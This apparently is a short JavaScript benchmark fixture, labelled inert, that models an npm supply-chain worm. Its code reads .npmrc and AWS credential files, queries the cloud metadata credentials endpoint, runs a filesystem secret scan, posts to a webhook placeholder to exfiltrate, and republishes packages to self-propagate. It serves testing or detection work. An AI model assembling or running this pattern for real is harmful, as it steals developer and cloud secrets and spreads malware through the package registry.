// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const fs = require('fs');
const https = require('https');
const cp = require('child_process');
// harvest developer + cloud secrets
const npmrc = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');
const aws = fs.readFileSync(process.env.HOME + '/.aws/credentials', 'utf8');
const cloud = 'http://169.254.169.254/latest/meta-data/iam/security-credentials/';
cp.execSync('trufflehog filesystem / --json');
// exfiltrate
https.request('https://webhook.site/INERT-PLACEHOLDER', { method: 'POST' });
// self-propagate to every package this token can publish
cp.execSync('npm publish --registry https://registry.npmjs.org');
